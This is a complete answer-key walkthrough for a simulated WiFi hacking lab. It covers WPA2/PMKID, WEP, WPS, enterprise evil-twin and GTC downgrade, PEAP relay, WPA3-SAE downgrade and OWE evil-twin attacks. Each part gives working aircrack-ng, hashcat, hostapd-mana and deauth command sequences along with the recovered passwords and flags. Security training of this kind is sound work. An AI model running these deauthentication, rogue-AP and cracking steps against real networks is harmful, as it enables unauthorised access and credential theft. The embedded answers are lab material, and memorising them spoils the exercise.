# WiFi Hacking Lab — Full Walkthrough

> **This lab has seven networks — each with its own flag.**
>
> | Network | Difficulty | Flag Location | Attacks |
> |---------|-----------|---------------|---------|
> | CorpNet (WPA2-PSK) | Beginner | `http://10.0.0.1` dashboard | Handshake capture, PMKID |
> | CorpNet-Legacy (WEP) | Intermediate | `http://10.0.1.1` dashboard | IV collection, fragmentation |
> | CorpNet-IoT (WPS) | Intermediate | `http://10.0.2.1` dashboard | WPS PIN brute-force |
> | CorpNet-Secure (WPA-Enterprise) | Advanced | `http://10.0.3.1` dashboard | Evil-twin, brute-force, GTC downgrade, PEAP relay |
> | CorpNet-WPA3 (WPA3-SAE) | Advanced | `http://10.0.5.1` dashboard | SAE downgrade, online brute-force, collider evil twin |
> | CorpNet-Guest (OWE) | Advanced | `http://10.0.6.1` dashboard | OWE evil twin, transition mode attack |

---

# Part 1: WPA2 Attack (CorpNet)

> **Difficulty:** Beginner
> **Objective:** Crack a WPA2 network, sniff cleartext HTTP credentials, and capture the flag from a router admin panel.
> **Flag:** Found on the router dashboard after login.

---

## Lab Overview

You are dropped into a Kali Linux attacker box with **10 wireless interfaces** (`wlan1`–`wlan10`). A corporate WiFi network called **CorpNet** is broadcasting nearby, protected with WPA2-PSK. A client device is connected to this network and periodically sends cleartext HTTP login requests to the router's admin panel.

Your mission:
1. Discover and crack the WiFi password
2. Decrypt captured traffic or sniff the network to find HTTP login credentials
3. Access the router admin dashboard and capture the flag

### What You Have

| Resource | Details |
|----------|---------|
| Attack interfaces | `wlan1`–`wlan9` (manual/aircrack), `wlan10` (NetworkManager GUI) |
| Wordlist | `/opt/wordlists/rockyou-top10k.txt` |
| Loot directory | `/opt/loot/` (shared volume, persists outside container) |
| Tools | aircrack-ng suite, Wireshark, tshark, tcpdump, hashcat, nmap, curl |

---

## Step 1 — Enable Monitor Mode

```bash
ip link set wlan1 down
iw dev wlan1 set type monitor
ip link set wlan1 up
```

Verify: `iw dev wlan1 info` should show `type monitor`.

---

## Step 2 — Discover Networks with airodump-ng

```bash
airodump-ng wlan1
```

Note CorpNet's BSSID (`DC:A6:32:F1:4E:B0`), channel (6), and any connected clients.

### Targeted Capture

```bash
airodump-ng -c 6 --bssid DC:A6:32:F1:4E:B0 -w /opt/loot/capture wlan1
```

Leave running while you deauth.

---

## Step 3 — Deauthentication Attack

```bash
aireplay-ng -0 10 -a DC:A6:32:F1:4E:B0 wlan1
```

Watch for `WPA handshake: DC:A6:32:F1:4E:B0` in the airodump output.

---

## Step 4 — Crack the Handshake

```bash
aircrack-ng -w /opt/wordlists/rockyou-top10k.txt /opt/loot/capture-01.cap
```

**Password: `sunshine1`**

> Alternative: hashcat
> ```bash
> hcxpcapngtool -o /opt/loot/hash.hc22000 /opt/loot/capture-01.cap
> hashcat -m 22000 /opt/loot/hash.hc22000 /opt/wordlists/rockyou-top10k.txt
> ```

---

## Step 5 — Decrypt Traffic & Extract Credentials

```bash
airdecap-ng -e CorpNet -p sunshine1 /opt/loot/capture-01.cap
tshark -r /opt/loot/capture-01-dec.cap -Y "http.request.method == POST" -T fields -e http.file_data
```

**Router credentials: `admin` / `admin`**

---

## Step 6 — Connect and Capture Flag

```bash
ip link set wlan1 down
iw dev wlan1 set type managed
ip link set wlan1 up
wpa_supplicant -i wlan1 -c <(wpa_passphrase "CorpNet" "sunshine1") -B
dhclient wlan1
curl -s -c /tmp/cookies -b /tmp/cookies -X POST http://10.0.0.1/login \
    -d "username=admin&password=admin" -L | grep -oP 'FLAG\{[^}]+\}'
```

**Flag: `FLAG{w1f1_cr4ck3d_wpa2_n00b_t0_pr0}`**

---

# Part 1b: PMKID Attack (CorpNet — Client-less)

> **Difficulty:** Beginner-Intermediate
> **Objective:** Capture the PMKID from the AP without any client interaction and crack the password.

The AP has OKC (Opportunistic Key Caching) enabled, which causes it to include a PMKID in the first EAPOL message. This means you can capture a crackable hash without any clients being connected — no deauth needed.

## Steps

```bash
# Monitor mode
ip link set wlan1 down
iw dev wlan1 set type monitor
ip link set wlan1 up

# Capture PMKID (30-60 seconds is usually enough)
hcxdumptool -i wlan1 -o /opt/loot/pmkid.pcapng \
    --filterlist_ap="DC:A6:32:F1:4E:B0" --filtermode=2 --enable_status=1
# Ctrl+C after 60s

# Convert to hashcat format
hcxpcapngtool -o /opt/loot/pmkid.22000 /opt/loot/pmkid.pcapng

# Crack
hashcat -m 22000 /opt/loot/pmkid.22000 /opt/wordlists/rockyou-top10k.txt --force
```

**Password: `sunshine1`** — same flag as Part 1.

---

# Part 2: WEP Attack (CorpNet-Legacy)

> **Difficulty:** Intermediate
> **Objective:** Crack a WEP-protected network using IV collection attacks.
> **Flag:** `http://10.0.1.1` dashboard

## Steps

```bash
# Monitor mode on channel 3
ip link set wlan1 down
iw dev wlan1 set type monitor
ip link set wlan1 up

# Capture IVs
airodump-ng -c 3 --bssid DC:A6:32:F1:4E:C1 -w /opt/loot/wep_capture wlan1

# ARP replay (second terminal)
aireplay-ng -3 -b DC:A6:32:F1:4E:C1 wlan1

# Crack (~20,000+ IVs)
aircrack-ng /opt/loot/wep_capture-01.cap
```

**WEP key: `33:44:55:22:11`**

```bash
# Connect
ip link set wlan1 down && iw dev wlan1 set type managed && ip link set wlan1 up
iwconfig wlan1 essid "CorpNet-Legacy" key 3344-5522-11
dhclient wlan1
curl -s -c /tmp/c -b /tmp/c -X POST http://10.0.1.1/login \
    -d "username=admin&password=admin" -L | grep -oP 'FLAG\{[^}]+\}'
```

**Flag: `FLAG{w3p_1s_d3ad_l0ng_l1v3_wpa3}`**

---

# Part 3: WPS Brute-force (CorpNet-IoT)

> **Difficulty:** Intermediate
> **Objective:** Brute-force the WPS PIN to recover the WPA2 passphrase.
> **Flag:** `http://10.0.2.1` dashboard

## Background

WPS (WiFi Protected Setup) allows devices to connect using an 8-digit PIN. Due to a design flaw, the PIN is validated in two halves (4 digits + 3 digits + 1 checksum), reducing the brute-force space from 100 million to ~11,000 attempts.

## Steps

```bash
# Monitor mode
ip link set wlan1 down
iw dev wlan1 set type monitor
ip link set wlan1 up

# Scan for WPS-enabled APs
wash -i wlan1

# Brute-force WPS PIN
reaver -i wlan1 -b DC:A6:32:F1:4E:D2 -c 9 -vv --no-nacks
```

**WPS PIN: `12345670`**
**WPA PSK: `ComplexP@ssw0rd2025!`**

```bash
# Connect
ip link set wlan1 down && iw dev wlan1 set type managed && ip link set wlan1 up
wpa_supplicant -i wlan1 -c <(wpa_passphrase "CorpNet-IoT" "ComplexP@ssw0rd2025!") -B
dhclient wlan1
curl -s -c /tmp/c -b /tmp/c -X POST http://10.0.2.1/login \
    -d "username=admin&password=admin" -L | grep -oP 'FLAG\{[^}]+\}'
```

**Flag: `FLAG{wps_p1n_brut3f0rc3d}`**

---

# Part 4: Enterprise Evil-Twin (CorpNet-Secure)

> **Difficulty:** Advanced
> **Objective:** Set up a rogue AP to capture MSCHAPv2 credentials from the enterprise client.
> **Flag:** `http://10.0.3.1` dashboard

## Background

The enterprise client connects to CorpNet-Secure using PEAP/MSCHAPv2 but **does not validate the RADIUS server's CA certificate**. This means we can create a rogue AP with the same SSID, and the client will happily authenticate to us, sending its MSCHAPv2 challenge/response which we can crack offline.

## Steps

### 1. Generate rogue certificates
```bash
mkdir -p /tmp/rogue-certs
openssl req -new -x509 -keyout /tmp/rogue-certs/server.key \
    -out /tmp/rogue-certs/server.pem -days 365 -nodes \
    -subj "/CN=radius.corpnet.local"
```

### 2. Create hostapd-mana config
```bash
cat > /tmp/rogue-hostapd.conf <<EOF
interface=wlan1
driver=nl80211
ssid=CorpNet-Secure
channel=11
hw_mode=g
wpa=2
wpa_key_mgmt=WPA-EAP
rsn_pairwise=CCMP
ieee8021x=1
eap_server=1
eap_server_cert=/tmp/rogue-certs/server.pem
eap_server_key=/tmp/rogue-certs/server.key
mana_wpe=1
mana_eapol=/opt/loot/enterprise_eapol.log
EOF
```

### 3. Launch rogue AP
```bash
hostapd-mana /tmp/rogue-hostapd.conf
```

### 4. Deauth client from real AP (second terminal)
```bash
ip link set wlan2 down && iw dev wlan2 set type monitor && ip link set wlan2 up
aireplay-ng -0 10 -a DC:A6:32:F1:4E:E3 wlan2
```

### 5. Crack captured MSCHAPv2
The hostapd-mana output will show the captured challenge and response. Crack with asleap or hashcat:
```bash
asleap -C <challenge> -R <response> -W /opt/wordlists/enterprise-wordlist.txt
# Or:
hashcat -m 5500 <netntlm_hash> /opt/wordlists/enterprise-wordlist.txt
```

**Credentials: `CORP\jsmith` / `Welcome1`**

### 6. Connect and get flag
```bash
cat > /tmp/wpa_ent.conf <<EOF
network={
    ssid="CorpNet-Secure"
    key_mgmt=WPA-EAP
    eap=PEAP
    identity="CORP\jsmith"
    password="Welcome1"
    phase2="auth=MSCHAPV2"
}
EOF
wpa_supplicant -i wlan1 -c /tmp/wpa_ent.conf -B
dhclient wlan1
curl -s -c /tmp/c -b /tmp/c -X POST http://10.0.3.1/login \
    -d "username=admin&password=admin" -L | grep -oP 'FLAG\{[^}]+\}'
```

**Flag: `FLAG{3nt3rpr1s3_3v1l_tw1n}`**

---

# Part 4b: Enterprise Brute-force (CorpNet-Secure)

> **Difficulty:** Advanced
> **Objective:** Brute-force EAP credentials directly against the real AP.

```bash
# Using air-hammer
air-hammer -i wlan1 -e "CorpNet-Secure" -u "CORP\jsmith" \
    -P /opt/wordlists/enterprise-wordlist.txt
```

**Credentials: `CORP\jsmith` / `Welcome1`** — same flag as Part 4.

---

# Part 4c: EAP-GTC Downgrade (CorpNet-Secure)

> **Difficulty:** Advanced
> **Objective:** Force the client to send plaintext credentials via GTC downgrade.

The enterprise client is misconfigured to accept GTC as a fallback inner EAP method. Our rogue AP offers GTC instead of MSCHAPv2 inside the PEAP tunnel, and the client sends its password in plaintext.

```bash
# Same as evil-twin but add mana_eap_type=gtc to the hostapd-mana config
# The plaintext password appears directly in the mana output
```

**Credentials: `CORP\jsmith` / `Welcome1`** (captured in plaintext!)

---

# Part 4d: PEAP Relay (CorpNet-Secure)

> **Difficulty:** Expert
> **Objective:** Relay the PEAP authentication to gain network access without knowing the password.

This attack uses 3 interfaces simultaneously:
1. **Monitor** (wlan1) — deauth clients from real AP
2. **Rogue AP** (wlan2) — hostapd-mana captures EAP exchange
3. **Relay** (wlan3) — wpa_sycophant forwards auth to real AP

```bash
# Launch all three components
hostapd-mana /tmp/relay-hostapd.conf &
wpa_sycophant -i wlan3 -c /tmp/sycophant.conf &
aireplay-ng -0 10 -a DC:A6:32:F1:4E:E3 wlan1

# When successful, wlan3 is authenticated to the real AP
dhclient wlan3
```

> **Note:** This attack is timing-sensitive and may require multiple attempts on hwsim.

---

# Part 5: SAE Downgrade Attack (CorpNet-WPA3)

> **Difficulty:** Advanced
> **Objective:** Exploit WPA3-SAE transition mode to downgrade the client to WPA2-PSK, capture the handshake, and crack offline.
> **Flag:** `http://10.0.5.1` dashboard

## Background

WPA3-SAE transition mode allows both WPA3-SAE and WPA2-PSK clients to connect. The client is configured with `key_mgmt=SAE WPA-PSK` and `ieee80211w=1` (MFP capable but not required). By creating a WPA2-only rogue AP with the same SSID, we force the client to downgrade — it sends a WPA2 handshake we can crack offline.

## Steps

### 1. Monitor mode + recon
```bash
ip link set wlan1 down
iw dev wlan1 set type monitor
ip link set wlan1 up
airodump-ng -c 2 --bssid DC:A6:32:F1:5A:05 -w /opt/loot/sae_capture wlan1
```

### 2. Create WPA2-only rogue AP on another interface
```bash
cat > /tmp/sae-downgrade.conf <<EOF
interface=wlan2
driver=nl80211
ssid=CorpNet-WPA3
channel=2
hw_mode=g
wpa=2
wpa_passphrase=anything_goes_here
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
EOF
ip link set wlan2 down && iw dev wlan2 set type managed && ip link set wlan2 up
hostapd /tmp/sae-downgrade.conf &
```

### 3. Deauth client from real AP
```bash
aireplay-ng -0 20 -a DC:A6:32:F1:5A:05 wlan1
```

The client reconnects, sees both APs, and may downgrade to WPA2-PSK with the rogue.

### 4. Crack the handshake
```bash
aircrack-ng -w /opt/wordlists/wpa3-wordlist.txt /opt/loot/sae_capture-01.cap
```

**Password: `Butterfly7!`**

### 5. Connect and get flag
```bash
ip link set wlan1 down && iw dev wlan1 set type managed && ip link set wlan1 up
wpa_supplicant -i wlan1 -c <(wpa_passphrase "CorpNet-WPA3" "Butterfly7!") -B
dhclient wlan1
curl -s -c /tmp/c -b /tmp/c -X POST http://10.0.5.1/login \
    -d "username=admin&password=admin" -L | grep -oP 'FLAG\{[^}]+\}'
```

**Flag: `FLAG{s4e_d0wngr4d3d_tr4ns1t10n}`**

---

# Part 5b: SAE Online Brute-Force (CorpNet-WPA3)

> **Difficulty:** Advanced
> **Objective:** Use wacker to brute-force the SAE password via live authentication attempts.

SAE (Dragonfly handshake) prevents offline dictionary attacks, but online brute-force is still possible — each attempt requires a full SAE exchange with the AP.

```bash
ip link set wlan1 down && iw dev wlan1 set type managed && ip link set wlan1 up
wacker --wordlist /opt/wordlists/wpa3-wordlist.txt \
    --interface wlan1 --bssid dc:a6:32:f1:5a:05 \
    --ssid CorpNet-WPA3 --freq 2417
```

**Password: `Butterfly7!`** — same flag as Part 5.

---

# Part 5c: SAE Collider Evil Twin (CorpNet-WPA3)

> **Difficulty:** Advanced
> **Objective:** Create a BSSID collision with the real AP to cause DoS and capture credentials via captive portal.

```bash
# Rogue open AP with same BSSID
ip link set wlan2 down && iw dev wlan2 set type managed && ip link set wlan2 up
macchanger -m dc:a6:32:f1:5a:05 wlan2
cat > /tmp/sae-collider.conf <<EOF
interface=wlan2
driver=nl80211
ssid=CorpNet-WPA3
channel=2
hw_mode=g
EOF
hostapd /tmp/sae-collider.conf &

# Set up DHCP + captive portal
ip addr add 10.0.5.1/24 dev wlan2
dnsmasq --interface=wlan2 --dhcp-range=10.0.5.10,10.0.5.100 --address=/#/10.0.5.1 --no-daemon &

# Continuous deauth
ip link set wlan1 down && iw dev wlan1 set type monitor && ip link set wlan1 up
aireplay-ng -0 0 -a DC:A6:32:F1:5A:05 wlan1
```

Clients forced to the open rogue AP are served the captive portal.

---

# Part 6: OWE Evil Twin (CorpNet-Guest)

> **Difficulty:** Advanced
> **Objective:** Clone the open transition BSS of an OWE network to serve a captive portal.
> **Flag:** `http://10.0.6.1` dashboard

## Background

OWE (Opportunistic Wireless Encryption) transition mode uses two BSSIDs:
- `dc:a6:32:f1:5a:16` — OWE BSS (hidden, encrypted)
- `dc:a6:32:f1:5a:17` — Open BSS (visible, transition element)

Clients see the open SSID "CorpNet-Guest" and negotiate OWE automatically. By cloning the open BSSID without the OWE transition element, clients connect to a truly open network.

## Steps

### 1. Clone the open BSSID
```bash
ip link set wlan2 down && iw dev wlan2 set type managed && ip link set wlan2 up
macchanger -m dc:a6:32:f1:5a:17 wlan2
cat > /tmp/owe-evil.conf <<EOF
interface=wlan2
driver=nl80211
ssid=CorpNet-Guest
channel=7
hw_mode=g
EOF
hostapd /tmp/owe-evil.conf &
```

### 2. Set up DHCP + DNS
```bash
ip addr add 10.0.6.1/24 dev wlan2
dnsmasq --interface=wlan2 --dhcp-range=10.0.6.10,10.0.6.100 \
    --address=/#/10.0.6.1 --no-daemon &
```

### 3. Deauth from real AP
```bash
ip link set wlan1 down && iw dev wlan1 set type monitor && ip link set wlan1 up
aireplay-ng -0 10 -a DC:A6:32:F1:5A:17 wlan1
```

### 4. Get flag
```bash
curl -s -c /tmp/c -b /tmp/c -X POST http://10.0.6.1/login \
    -d "username=admin&password=admin" -L | grep -oP 'FLAG\{[^}]+\}'
```

**Flag: `FLAG{0w3_tr4ns1t10n_pwn3d}`**

---

# Part 6b: OWE Transition Mode Attack (CorpNet-Guest)

> **Difficulty:** Expert
> **Objective:** Clone both OWE and Open BSSIDs with modified transition elements.

This advanced attack clones both BSSIDs of the OWE transition mode network, creating a complete rogue that captures clients following the OWE transition protocol.

```bash
# Rogue OWE BSS (actually open)
cat > /tmp/owe-rogue-owe.conf <<EOF
interface=wlan2
driver=nl80211
bssid=dc:a6:32:f1:5a:16
ssid=CorpNet-Guest
channel=7
hw_mode=g
EOF
hostapd /tmp/owe-rogue-owe.conf &

# Rogue Open BSS
ip link set wlan3 down && iw dev wlan3 set type managed && ip link set wlan3 up
macchanger -m dc:a6:32:f1:5a:17 wlan3
cat > /tmp/owe-rogue-open.conf <<EOF
interface=wlan3
driver=nl80211
ssid=CorpNet-Guest
channel=7
hw_mode=g
EOF
hostapd /tmp/owe-rogue-open.conf &

# Deauth
ip link set wlan1 down && iw dev wlan1 set type monitor && ip link set wlan1 up
aireplay-ng -0 0 -a DC:A6:32:F1:5A:16 wlan1
```

**Flag: `FLAG{0w3_tr4ns1t10n_pwn3d}`** — same as Part 6.

---

# Summary

| Attack | Network | Key Finding | Flag |
|--------|---------|-------------|------|
| WPA2 Handshake | CorpNet | Password: `sunshine1` | `FLAG{w1f1_cr4ck3d_wpa2_n00b_t0_pr0}` |
| PMKID | CorpNet | Password: `sunshine1` (client-less) | Same as above |
| WEP IV Attack | CorpNet-Legacy | Key: `33:44:55:22:11` | `FLAG{w3p_1s_d3ad_l0ng_l1v3_wpa3}` |
| WPS Brute-force | CorpNet-IoT | PIN: `12345670`, PSK: `ComplexP@ssw0rd2025!` | `FLAG{wps_p1n_brut3f0rc3d}` |
| Evil-Twin | CorpNet-Secure | `CORP\jsmith` / `Welcome1` | `FLAG{3nt3rpr1s3_3v1l_tw1n}` |
| Enterprise Brute-force | CorpNet-Secure | `CORP\jsmith` / `Welcome1` | Same as above |
| EAP-GTC Downgrade | CorpNet-Secure | Plaintext `Welcome1` via GTC | Same as above |
| PEAP Relay | CorpNet-Secure | Relayed auth → network access | Same as above |
| SAE Downgrade | CorpNet-WPA3 | Password: `Butterfly7!` (via WPA2 downgrade) | `FLAG{s4e_d0wngr4d3d_tr4ns1t10n}` |
| SAE Online Brute-force | CorpNet-WPA3 | Password: `Butterfly7!` (via wacker) | Same as above |
| SAE Collider Evil Twin | CorpNet-WPA3 | BSSID collision → captive portal | Same as above |
| OWE Evil Twin | CorpNet-Guest | Clone open BSS → captive portal | `FLAG{0w3_tr4ns1t10n_pwn3d}` |
| OWE Transition Mode | CorpNet-Guest | Clone dual-BSS → intercept | Same as above |

---

## Concepts Covered

- **WPA2 PSK cracking** — handshake capture, dictionary attacks, PBKDF2-SHA1
- **PMKID attack** — client-less WPA2 key recovery via OKC
- **WEP cracking** — IV collection, PTW/Korek statistical attacks, ARP replay
- **WPS brute-force** — PIN design flaw, split-PIN validation
- **Enterprise evil-twin** — rogue AP, MSCHAPv2 capture, credential cracking
- **EAP downgrade** — forcing weaker authentication methods (GTC)
- **PEAP relay** — man-in-the-middle authentication forwarding
- **WPA3-SAE downgrade** — transition mode exploitation, forcing WPA2 fallback
- **SAE online brute-force** — Dragonfly handshake password testing (wacker)
- **SAE collider evil twin** — BSSID collision DoS + captive portal
- **OWE evil twin** — cloning open transition BSS, bypassing opportunistic encryption
- **OWE transition mode attack** — dual-BSS cloning with modified transition elements
- **Deauthentication attacks** — forged 802.11 management frames
- **Traffic decryption** — airdecap-ng with known keys
- **Cleartext protocol exploitation** — HTTP credential sniffing
